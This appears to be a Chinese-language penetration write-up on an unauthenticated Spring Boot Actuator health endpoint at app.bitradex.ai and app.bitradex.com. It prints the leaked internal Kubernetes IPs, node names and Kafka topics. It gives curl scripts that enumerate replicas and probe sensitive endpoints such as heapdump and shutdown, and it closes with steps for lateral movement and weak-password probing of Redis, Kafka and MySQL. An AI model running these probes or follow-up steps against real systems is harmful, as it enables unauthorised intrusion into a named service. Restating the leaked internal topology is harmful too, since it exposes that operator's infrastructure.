# Spring Boot Actuator /actuator/health 未鉴权 → K8s / MySQL / Redis / Kafka 内网拓扑泄露

## 结论
`app.bitradex.ai`、`app.bitradex.com`（均为 Cloudflare 前置、同一个 `gateway-app` Spring Boot 3 服务）
未做鉴权即暴露 Actuator `/actuator` 与 `/actuator/health*`。匿名 GET 即可拿到 Pod IP、宿主节点名、
命名空间、Pod 名、ServiceAccount、MySQL 类型、Redis 集群规模、Kafka 消费组与在用 topic，
属未授权信息泄露（medium），直接为内网横向提供资产坐标。

- 确认暴露端点：`/actuator`、`/actuator/health`、`/actuator/health/{*path}`
- 泄露内容：K8s（nodeName/podIp/hostIp/namespace/podName/serviceAccount/labels）、db=MySQL、
  redis cluster_size=3 slots_up=16384、kafka topicsInUse
- 同族入口：`app.bitradex.ai` 与 `app.bitradex.com` 是同一套 gateway-app 的两个入口；
  客户端日志里的历史 apiHost（`app.bitradexapp.net`）已悬空，`app.bitradex.com` 成为替代入口。
- 对照：`api.bitradex.ai/actuator/health` = 401；`www.bitradex.ai/actuator/health` = Next.js 404
  （说明不是 CDN 统一放行，而是源站应用自身未鉴权）

## 前置条件
1. 能访问目标域名（本例经 Cloudflare 直达源站，未触发人机挑战）。
2. 无需任何账号、Token、Cookie、特殊 Header。
3. 目标为 Spring Boot 应用且 Actuator 暴露、health 的 show-details != never。

## 复现步骤与实测回显

### 1) Actuator 根端点 —— 确认框架与暴露面
```http
GET /actuator HTTP/2
Host: app.bitradex.ai
User-Agent: Mozilla/5.0
```
```http
HTTP/2 200
content-type: application/vnd.spring-boot.actuator.v3+json

{"_links":{
  "self":{"href":"https://app.bitradex.ai:80/actuator"},
  "health":{"href":"https://app.bitradex.ai:80/actuator/health"},
  "health-path":{"href":"https://app.bitradex.ai:80/actuator/health/{*path}"}
}}
```
`v3+json` 说明是 Spring Boot 3.x；`_links` 里出现 `health` / `health-path` 即可继续。

### 2) health —— 一次读全 K8s / DB / Redis / Kafka 拓扑
```http
GET /actuator/health HTTP/2
Host: app.bitradex.ai
User-Agent: Mozilla/5.0
```
```json
{
  "status": "UP",
  "components": {
    "kubernetes": {
      "status": "UP",
      "details": {
        "nodeName": "ip-10-18-166-224.ap-northeast-1.compute.internal",
        "podIp": "10.18.173.111",
        "hostIp": "10.18.166.224",
        "namespace": "default",
        "podName": "gateway-app-75b795ccb4-7cvw2",
        "serviceAccount": "default",
        "inside": true
      }
    },
    "db":    {"status": "UP", "details": {"database": "MySQL"}},
    "redis": {"status": "UP", "details": {"cluster_size": 3, "slots_up": 16384}},
    "binders": {
      "kafka-common-binder": {
        "details": {
          "topicsInUse": ["API_STATISTICS", "USER_IP_PARSE", "USER_TOKEN_INVALID_BEFORE", "RISK_OBJ_DISALLOWED_BEHAVIOR"],
          "listenerContainers": [{"groupId": "gateway-app-75b795ccb4-7cvw2"}]
        }
      }
    }
  }
}
```
要点解读：
- `nodeName`/`hostIp` 前缀 `ip-10-18-...` 是 AWS EC2 私有 DNS 命名（ap-northeast-1 = 东京），
  直接给出宿主节点 IP 与可用区。
- `podIp` 落在 `10.18.0.0/16`（K8s Pod 网段），节点在 `10.18.166.0/24`，
  两者不同段 → 可作为内网横向的起点坐标。
- `podName` 前缀 `gateway-app-` 即 Deployment 名，可推测同集群其它微服务命名规律。
- `topicsInUse` 暴露业务 Kafka 主题（统计、IP 解析、token 失效、风控行为），可用于推测业务架构。

### 3) 第二入口：app.bitradex.com（同一 gateway-app，不同副本）
```http
GET /actuator HTTP/2
Host: app.bitradex.com
```
```http
HTTP/2 200
{"_links":{"self":{"href":"https://app.bitradex.com:80/actuator"},"health":{"href":"https://app.bitradex.com:80/actuator/health"},"health-path":{...}}}
```
```http
GET /actuator/health HTTP/2
Host: app.bitradex.com
```
```json
{"status":"UP","components":{
  "kubernetes":{"details":{
    "nodeName":"ip-10-18-139-201.ap-northeast-1.compute.internal",
    "podIp":"10.18.134.59",
    "hostIp":"10.18.139.201",
    "namespace":"default",
    "podName":"gateway-app-75b795ccb4-8hnf8",
    "serviceAccount":"default",
    "labels":{"sidecar.bitradex.com/cpf.agent.enabled":"true"}
  }},
  "db":{"details":{"database":"MySQL"}},
  "redis":{"details":{"cluster_size":3,"slots_up":16384}},
  "binders":{"kafka-common-binder":{...}}
}}
```
说明：同一应用的不同入口会落到不同 Pod/节点，逐个入口都打一遍可拼出更完整的副本清单。

### 4) 枚举副本 —— 每次请求可能落到不同 Pod
```http
GET /actuator/health/kubernetes HTTP/2
Host: app.bitradex.ai
```
```json
{"status":"UP","details":{"nodeName":"ip-10-18-145-201.ap-northeast-1.compute.internal","podIp":"10.18.158.88", ...}}
```
重复请求收集到的 Pod IP 至少包括 `10.18.173.111`、`10.18.158.88`、`10.18.134.59`；
宿主节点包括 `ip-10-18-166-224`、`ip-10-18-145-201`、`ip-10-18-139-201`。

### 5) 其余端点穷举（本例未开放）
```bash
for p in info env configprops beans heapdump jolokia prometheus loggers threaddump mappings refresh shutdown gateway/routes health/db health/redis; do
  printf '%-16s ' "$p"
  curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "https://app.bitradex.ai/actuator/$p"
done
```
全部 404 → 仅暴露 health 系列，到此为止，不投入 RCE 方向的臆测（CVE-2022-22947 不适用）。

## 一键探测脚本
```bash
T=https://app.bitradex.ai   # 换任一同族入口
# 1) 根端点
curl -si "$T/actuator" | head -20
# 2) 拓扑
curl -s "$T/actuator/health" | jq .
# 3) 枚举副本
for i in $(seq 1 20); do curl -s "$T/actuator/health/kubernetes"; echo; done \
  | jq -r '.details.podIp' | sort -u
# 4) 端点面
for p in info env configprops beans heapdump jolokia prometheus loggers threaddump mappings refresh shutdown gateway/routes; do
  printf '%-14s ' "$p"; curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "$T/actuator/$p"
done
```

## 判据
- `/actuator` 200 + `application/vnd.spring-boot.actuator.v3+json` + `_links.health` → Actuator 未鉴权（Boot 3）。
- `/actuator/health` 200 + `components.kubernetes.details.podIp` 有值 → 成立且拿到内网坐标。
- 只回 `{"status":"UP"}` 无 details → show-details=never，不算本漏洞，收益为零。
- 必须做同域对照（api./www. 子域可能 401 或前端 404），排除 CDN 统一放行造成的假阳性。

## 失败/误判常见原因
- 打的是 CDN 边缘而非源站：先看响应头（cf-ray / server）与同域其它子域对照；必要时 `--resolve` 指源站。
- 路径有前缀：不少网关把 Actuator 挂在 `/xxx/actuator`，从 JS/网关配置里找前缀。
- 404 返回大段 HTML → SPA/Next.js 兜底页，不是 Actuator。
- 401/403 → 该实例启用了 Spring Security，本条不适用（可只试 health，部分配置只放行 health）。
- 只发一次就拿一个 Pod IP 就收工：多打几十次、多试几个入口，可枚举多个副本与多个宿主节点。
- 只测一个域名就下结论：同一 gateway-app 常绑多个域名，客户端/APK 中 apiHost 的替代域名往往仍存活。

## 后续可做的事
1. 资产坐标：把 `10.18.x.x` Pod 段与节点段登记，规划同 VPC 探测。
2. 若拿到内网访问能力，按 Redis（cluster_size=3）/ Kafka / MySQL 拓扑做未授权与弱口令探测。
3. 用 `gateway-app` 命名规律在集群 DNS/服务发现里找同族服务，继续找 actuator。
